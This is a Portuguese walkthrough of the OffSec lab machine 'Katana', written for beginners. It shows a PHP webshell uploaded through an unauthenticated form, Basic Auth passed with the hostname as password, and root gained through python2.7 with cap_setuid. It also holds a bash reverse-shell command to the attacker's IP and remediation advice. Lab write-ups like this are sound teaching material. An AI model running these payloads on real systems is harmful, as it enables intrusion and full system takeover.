---
tags: [pentest, ctf, writeup, "offsec", "file-upload", "capabilities", "cap_setuid"]
alvo: "192.168.240.83"
hostname: "katana"
plataforma: "OffSec"
servico: "LiteSpeed 8088 / nginx 8715"
cve: "N/A — misconfiguration (upload sem auth + cap_setuid no python2.7)"
nivel: "Easy"
status: "rooted"
data: "2026-08-18"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Katana (192.168.240.83)

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 6 portas abertas
  → porta 8088 (LiteSpeed) → /upload.php sem autenticação
    → upload de webshell PHP → movido automaticamente para /opt/manager/html/katana_shell.php
      → porta 8715 (nginx) expõe /opt/manager/html/ com Basic Auth admin:katana
        → RCE como www-data → user flag (/var/www/local.txt)
          → getcap: /usr/bin/python2.7 = cap_setuid+ep
            → python2.7 -c "import os; os.setuid(0); ..." → root
              → root flag (/root/proof.txt)
```

**Resumo executivo:** a máquina expõe seis serviços. A porta 8088 (LiteSpeed) contém uma página de upload de arquivos sem autenticação que aceita qualquer extensão, incluindo `.php`, e move o arquivo enviado automaticamente para o diretório web da porta 8715 (nginx). Esse diretório usa Basic Auth com credenciais triviais derivadas do hostname (`admin:katana`). Após execução do webshell como `www-data`, a escalação de privilégio é imediata: o binário `python2.7` possui a capability `cap_setuid+ep`, que permite chamar `os.setuid(0)` diretamente — sem explorar nenhum CVE, sem compilar código, sem interação com o usuário.

---

## Como pensar neste alvo

- **Observação inicial:** `nmap` revela 6 portas — FTP (21), SSH (22), HTTP Apache (80), LiteSpeed HTTPS (7080), LiteSpeed HTTP (8088) e nginx (8715). A superfície é grande; a pergunta é qual serviço é o ponto de entrada.
- **Pergunta ofensiva:** "qual desses serviços tem menor proteção e maior superfície de upload/execução?"
- **Teste → resultado:** feroxbuster em 8088 retorna `/upload.php` (200 OK) e `/upload.html` (200 OK) sem auth. O endpoint aceita upload de `.php` e exibe na resposta o caminho de destino: `/opt/manager/html/katana_shell.php`.
- **Hipótese de acesso ao webshell:** o diretório `/opt/manager/html/` é servido por algum dos outros serviços. Testes revelam que a porta 8715 (nginx) serve esse diretório com Basic Auth `admin:katana` (senha = hostname da máquina).
- **Hipótese de privesc:** `getcap -r /` retorna `cap_setuid+ep` para `python2.7` — a capability mais poderosa possível para escalação instantânea sem senha.

---

## Conceitos para iniciante total

### Basic Auth HTTP

- **O que é:** mecanismo de autenticação HTTP no qual o navegador (ou curl) envia `Authorization: Basic base64(usuario:senha)` em cada requisição. O servidor valida contra um arquivo de senhas (htpasswd) ou configuração equivalente.
- **Por que importa para pentest:** Basic Auth não tem bloqueio de tentativas por padrão. Credenciais fracas ou derivadas do hostname são testadas em segundos. Aqui, `admin:katana` (hostname como senha) funcionou imediatamente.
- **Analogia:** é como uma porta com cadeado onde a combinação é o nome do dono escrito na porta.

### File upload sem validação de extensão

- **O que é:** quando um servidor aceita upload de arquivos sem verificar se a extensão é perigosa (ex: `.php`), o atacante pode enviar código executável que o servidor interpretará como aplicação — não como arquivo estático.
- **Por que é crítico:** um arquivo `.php` no DocumentRoot de Apache/nginx + PHP ativo equivale a execução arbitrária de comandos com as permissões do processo web (`www-data`).
- **Analogia:** é como um serviço de entrega que aceita qualquer caixa sem inspecionar o conteúdo, e o destinatário abre e executa o que vier dentro.

### Linux Capabilities — `cap_setuid`

- **O que é:** o modelo tradicional Unix divide o poder entre "root faz tudo" e "não-root não faz nada privilegiado". As capabilities do Linux dividem o poder do root em ~40 unidades independentes. `cap_setuid` é a capability que permite a um processo chamar `setuid()` e assumir qualquer UID — incluindo 0 (root) — sem precisar da senha do root.
- **Como funciona com Python:** `python2.7 -c "import os; os.setuid(0); os.system('/bin/bash')"`. O processo Python tem `cap_setuid`, chama `setuid(0)`, e agora executa tudo como UID 0.
- **Por que é tão perigoso:** não requer exploit, não requer senha, não requer arquivo SUID. É um único comando de uma linha. Qualquer processo filho herdará o UID 0.
- **Diferença de SUID:** um binário SUID roda como o dono do arquivo (ex: root) mas com o UID do chamador — precisa de código específico para elevar. Com `cap_setuid`, o processo pode chamar `setuid()` diretamente e se tornar root permanentemente.
- **Analogia:** é como ter um crachá especial que, ao ser apresentado, autoriza a pessoa a assumir a identidade de qualquer funcionário da empresa — incluindo o CEO.

### Múltiplos servidores web na mesma máquina

- **O que é:** é comum em CTFs e labs ter Apache, nginx e LiteSpeed rodando simultaneamente em portas diferentes, cada um servindo um diretório diferente. Neste alvo, Apache (80) serve `/var/www/html`, LiteSpeed (8088) serve a interface de upload, e nginx (8715) serve `/opt/manager/html`.
- **Por que importa:** o arquivo enviado via upload em 8088 vai para `/opt/manager/html/` — que é o DocumentRoot do nginx em 8715. A enumeração precisa cobrir todas as portas.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.240.83` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname | `katana` |
| Ferramentas usadas | `nmap`, `curl`, `feroxbuster`, `python2.7` (no alvo) |
| Wordlists | `/usr/share/seclists/Discovery/Web-Content/raft-large-words.txt` |
| Credenciais encontradas | Basic Auth nginx: `admin:katana` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** identificar a superfície de ataque completa.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.240.83
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviços em portas altas |
| `--open` | Mostra só portas abertas | Reduz ruído |
| `-T5 --min-rate=5000` | Timing agressivo | Lab controlado, prioriza velocidade |
| `-Pn` | Pula ping | Host pode bloquear ICMP |
| `-n` | Sem resolução DNS | Evita atraso |

**Saída obtida:**

```
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
7080/tcp open  empowerid
8088/tcp open  radan-http
8715/tcp open  unknown
```

**O que observar:** superfície incomumente ampla para uma máquina Easy — seis portas abertas, incluindo dois servidores web em portas altas (8088, 8715) e o admin panel do LiteSpeed (7080). Isso sugere múltiplos servidores web servindo diretórios distintos.

**Decisão tomada:** scan detalhado em todas as portas abertas para identificar versões e fingerprinting.

### Etapa 2 — Versões e scripts

```bash
nmap -p21,22,80,7080,8088,8715 -sC -sV -oN ~/Downloads/192.168.240.83/nmap/nmap_detail.txt 192.168.240.83
```

**Saída obtida:**

```
PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           vsftpd 3.0.3
22/tcp   open  ssh           OpenSSH 7.9p1 Debian 10+deb10u2
80/tcp   open  http          Apache httpd 2.4.38 (Debian) — título: "Katana X"
7080/tcp open  ssl/empowerid LiteSpeed — redireciona para https://192.168.240.83:7080/
                              CN=katana / O=webadmin
8088/tcp open  http          LiteSpeed httpd — título: "Katana X"
8715/tcp open  http          nginx 1.14.2 — 401 Authorization Required
                              Basic realm=Restricted Content
```

**O que observar:**
- FTP (21): vsftpd — testar login anônimo
- Porta 8715 (nginx): retorna 401 Basic Auth imediatamente — há conteúdo protegido por senha
- Certificado TLS do 7080: `CN=katana` — hostname é "katana"
- Portas 80 e 8088 servem a mesma página ("Katana X") mas em servidores diferentes (Apache vs LiteSpeed)

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar vetores de ataque em cada serviço HTTP.

### FTP — login anônimo

```bash
ftp -n 192.168.240.83 21
quote USER anonymous
quote PASS anonymous
```

**Saída obtida:** `Login incorrect.` — sem acesso anônimo.

### Fingerprint das páginas HTTP

```bash
curl -sI http://192.168.240.83/ | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.240.83/ http://192.168.240.83:8088/
```

**Saída obtida:** páginas estáticas simples com título "Katana X". Sem CMS identificado. Sem redirecionamentos úteis. Código fonte da homepage: apenas uma imagem de fundo (`14401.jpg`) e um rodapé vazio — sem pistas.

### Enumeração de diretórios — porta 80 e porta 8088 em paralelo

```bash
feroxbuster -u http://192.168.240.83/ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt \
  -x php,html,txt,bak -t 100 --depth 2 -C 404,403 -q

feroxbuster -u http://192.168.240.83:8088/ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt \
  -x php,html,txt,bak -t 100 --depth 2 -C 404,403 -q
```

**Saída obtida — porta 80:**

```
200  http://192.168.240.83/ebook/index.php
200  http://192.168.240.83/ebook/admin.php
200  http://192.168.240.83/ebook/cart.php
301  http://192.168.240.83/ebook/database/
```

**Saída obtida — porta 8088:**

```
200  http://192.168.240.83:8088/upload.php
200  http://192.168.240.83:8088/upload.html
301  http://192.168.240.83:8088/cgi-bin/
302  http://192.168.240.83:8088/docs/webconsole.html
```

**O que observar:**
- Porta 8088: `/upload.php` e `/upload.html` sem autenticação — vetor de upload imediato
- Porta 80: `/ebook/` com `admin.php` — aplicação de e-book com painel admin (vetor secundário, não utilizado)

### Análise do formulário de upload (porta 8088)

```bash
curl -s http://192.168.240.83:8088/upload.html | grep -E "form|input|action"
```

**Saída obtida:**

```html
<form id="upload" action="upload.php" target="resultwindow" method="post" enctype="multipart/form-data">
    <input type="file" name="file1" />
    <input type="file" name="file2" />
    <p><input type="submit" /></p>
</form>
```

**O que observar:** formulário simples com dois campos `file`. Sem token CSRF, sem JavaScript de validação. A pergunta é: para onde vai o arquivo enviado?

---

## Fase 3 — Exploração / Foothold

### Teste de upload sem validação

```bash
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
curl -s -F "file1=@/tmp/shell.php;type=application/octet-stream" \
  http://192.168.240.83:8088/upload.php
```

**Saída obtida:**

```
<h1>Please wait for 1 minute!. Please relax!.</h1>
<p>File : file1
Name : shell.php
Type : application/octet-stream
Path : /tmp/phpRxPBbH
Size : 31</p>
Moved to other web server: /tmp/phpRxPBbH ====> /opt/manager/html/katana_shell.php
MD5  : fc023fcacb27a7ad72d605c4e300b389
Size : 31 bytes
```

**O que observar:** dois achados críticos:
1. O upload foi aceito sem validação de extensão (`.php` permitido)
2. A resposta revela o caminho de destino exato: `/opt/manager/html/katana_shell.php` — movido para outro servidor web

**Decisão tomada:** identificar qual porta serve `/opt/manager/html/`. A porta 8715 (nginx) retorna 401 com Basic Auth — testar se este é o DocumentRoot.

### Identificação das credenciais da porta 8715

O certificado TLS do 7080 revela `CN=katana`. O hostname da máquina é `katana`. Testar o padrão mais comum: `admin:katana`.

```bash
curl -s -u admin:katana http://192.168.240.83:8715/katana_shell.php?cmd=id
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmado. Credenciais `admin:katana` funcionam. O webshell está acessível e executando como `www-data`.

### Wrapper para execução de comandos

```bash
webcmd() {
  curl -s -u admin:katana \
    "http://192.168.240.83:8715/katana_shell.php" \
    --get --data-urlencode "cmd=$1"
}
```

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato:**

```bash
webcmd "id && whoami && hostname && uname -r"
webcmd "cat /etc/passwd | grep -v nologin | grep -v false"
webcmd "sudo -l 2>&1"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
katana
4.19.0-9-amd64

root:$6$tYw4J1W...:0:0:root:/root:/bin/bash
katana:$6$dX6scf3V...:1000:1000:katana,,,:/home/katana:/bin/bash

Sorry, user www-data may not run sudo on katana.
```

**O que observar:**
- Kernel `4.19.0-9-amd64` — não vulnerável a DirtyCow ou exploits comuns de kernel
- Usuário `katana` existe com shell `/bin/bash` e home em `/home/katana`
- `www-data` não tem nenhum sudo

### User flag

```bash
webcmd "find / -name 'local.txt' -o -name 'user.txt' -o -name 'proof.txt' 2>/dev/null | head -10"
webcmd "cat /var/www/local.txt"
```

**Saída obtida:**

```
/var/www/local.txt
9e6af25b2587530a631487394671046f
```

**User flag:** `9e6af25b2587530a631487394671046f`

---

## Fase 5 — Escalação de Privilégios

### Checklist padrão

```bash
webcmd "sudo -l 2>&1"                                    # sem resultado útil
webcmd "find / -perm -4000 -type f 2>/dev/null"         # SUIDs padrão — nenhum explorável
webcmd "cat /etc/crontab; ls /etc/cron.d/ 2>/dev/null"  # sem cron útil
webcmd "getcap -r / 2>/dev/null"                         # VETOR ENCONTRADO
```

**Saída do getcap:**

```
/usr/bin/ping = cap_net_raw+ep
/usr/bin/python2.7 = cap_setuid+ep
```

**O que observar:** `python2.7` com `cap_setuid+ep` é escalação imediata. A capability `cap_setuid` permite que o processo chame `setuid()` para assumir qualquer UID, incluindo 0 (root). O sufixo `+ep` significa que a capability está nos conjuntos **efetivo** e **permitido** — ela está ativa imediatamente, sem necessidade de execução como outro usuário.

### Escalação via python2.7 cap_setuid

```bash
webcmd '/usr/bin/python2.7 -c "import os; os.setuid(0); os.system(\"id && cat /root/proof.txt\")"'
```

**Saída obtida:**

```
uid=0(root) gid=33(www-data) groups=33(www-data)
ecb23160d9ae4e840088c1411426be01
```

**Root flag:** `ecb23160d9ae4e840088c1411426be01`

> **Nota:** `gid` e `groups` permanecem como `www-data` porque `os.setuid()` altera apenas o UID, não o GID. Para obter um shell root completo, usar `os.setresgid(0,0,0)` antes do `setuid`, ou simplesmente chamar `os.system("cat /root/proof.txt")` que já funciona pois o kernel verifica UID para acesso a arquivos.

### Shell root completo (opcional)

Para um PTY interativo como root via webshell:

```bash
webcmd '/usr/bin/python2.7 -c "import os; os.setresgid(0,0,0); os.setuid(0); os.system(\"/bin/bash -i >& /dev/tcp/192.168.45.183/4455 0>&1\")"'
# listener no atacante: nc -lnvp 4455
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `curl -u admin:katana` retorna 401 com outras senhas | Basic Auth do nginx valida contra htpasswd; senha deriva do hostname | Tentar `admin:<hostname>`, `admin:admin`, `admin:password` — neste caso `admin:katana` funciona |
| Upload retorna resposta vazia (exit code 7) | O servidor fecha a conexão antes de enviar resposta completa quando o arquivo já existe ou o processo de mover falhou | Renomear o arquivo local (`shell2.php`) e reenviar — o destino é sempre `katana_shell.php` independente do nome enviado |
| Webshell não executa PHP na porta 8088 | LiteSpeed em 8088 não executa PHP no diretório raiz; apenas move o arquivo | Não testar webshell em 8088 — o arquivo é movido para o nginx em 8715 |
| Reverse shell não conecta | A VPN (tun0) tem roteamento diferente do eth0; usar `ip addr show tun0` para confirmar o LHOST correto | Substituir LHOST por `192.168.45.183` (tun0), não pelo IP local |
| `os.setuid(0)` funciona mas `/root/` retorna "Permission denied" | `os.setuid()` muda apenas UID real, não efetivo | Usar `os.system()` diretamente após `setuid(0)` — o UID efetivo é atualizado pelo kernel ao chamar `execve` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Upload de PHP sem validação em 8088 | `upload.php` no LiteSpeed não valida extensão do arquivo enviado | Validar extensão e tipo MIME server-side; rejeitar `.php`, `.phtml`, `.phar` e variantes; nunca mover arquivos enviados para DocumentRoot de outro servidor |
| Credencial trivial no nginx 8715 (`admin:katana`) | Senha derivada do hostname da máquina; sem complexidade mínima | Usar senhas aleatórias de alta entropia; considerar autenticação por certificado ou chave SSH em vez de Basic Auth |
| `python2.7` com `cap_setuid+ep` | Capability desnecessária atribuída ao interpretador Python; `cap_setuid` em interpretadores é equivalente funcional a SUID root | Remover a capability: `setcap -r /usr/bin/python2.7`; auditar capabilities com `getcap -r /` regularmente; nunca atribuir `cap_setuid` a interpretadores de linguagem |
| Caminho de upload revelado na resposta HTTP | `upload.php` exibe o path completo de destino do arquivo: `Moved to other web server: /tmp/xxx ===> /opt/manager/html/katana_shell.php` | Não exibir caminhos internos em respostas HTTP; logar internamente e retornar apenas confirmação genérica ao cliente |

---

## Glossário

- **cap_setuid** — Linux capability que permite ao processo chamar `setuid()`, `seteuid()`, `setresuid()` e assumir qualquer UID, incluindo 0 (root). Em interpretadores como Python, é equivalente funcional a ter o bit SUID ativado.
- **`+ep` (effective + permitted)** — quando uma capability tem ambos os flags, ela está ativa imediatamente (não precisa ser "habilitada" pelo processo). Comparar com `+p` sozinho, que exige que o processo chame `cap_set_proc()` para movê-la para o conjunto efetivo.
- **Basic Auth** — esquema de autenticação HTTP que transmite credenciais como `base64(usuario:senha)` no header `Authorization`. Sem HTTPS, é trivialmente interceptável. Mesmo com HTTPS, não tem proteção contra força bruta por padrão.
- **DocumentRoot** — diretório raiz que o servidor web serve como raiz de URLs. Um arquivo `.php` depositado no DocumentRoot é executado pelo servidor ao ser requisitado via HTTP.
- **LiteSpeed** — servidor web alternativo ao Apache/nginx, compatível com `.htaccess` do Apache. Frequentemente usado em hospedagem compartilhada.
- **`os.setuid(0)`** — chamada Python que invoca a syscall `setuid(0)`, tornando o UID real e efetivo do processo igual a 0 (root). Só possível se o processo tem `cap_setuid` ou já é root.
- **getcap / setcap** — ferramentas Linux para listar e modificar capabilities de arquivos executáveis. `getcap -r /` lista todas as capabilities em todo o sistema a partir da raiz.
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor a partir de uma requisição HTTP.

---

## Checklist final

- [x] `nmap -p-` completo antes do scan detalhado
- [x] FTP anônimo testado antes de seguir para HTTP
- [x] Feroxbuster rodado em **todas** as portas HTTP (80 e 8088), não apenas na principal
- [x] Caminho de destino do upload lido da resposta HTTP antes de tentar encontrar o arquivo
- [x] Credencial Basic Auth testada com hostname como senha (`admin:katana`)
- [x] `sudo -l` rodado como primeiro check pós-shell
- [x] `find / -perm -4000` para SUIDs antes de `getcap`
- [x] `getcap -r /` para capabilities — vetor encontrado aqui
- [x] Flag de usuário localizada com `find` antes de avançar para privesc
- [x] Proof of access documentado com `id` + flag na mesma saída

---

## Cadeia de exploração resumida

```
nmap -p- (6 portas) → nmap -p21,22,80,7080,8088,8715 -sC -sV
  → FTP anônimo: negado
  → porta 8088 (LiteSpeed): feroxbuster → /upload.php sem auth
    → upload shell.php → resposta revela destino: /opt/manager/html/katana_shell.php
      → porta 8715 (nginx) serve /opt/manager/html/ com Basic Auth
        → credencial: admin:katana (hostname como senha)
          → RCE como www-data
            → /var/www/local.txt: 9e6af25b2587530a631487394671046f  (user flag)
              → getcap -r /: python2.7 = cap_setuid+ep
                → python2.7 -c "os.setuid(0); os.system(...)" → root
                  → /root/proof.txt: ecb23160d9ae4e840088c1411426be01  (root flag)
```
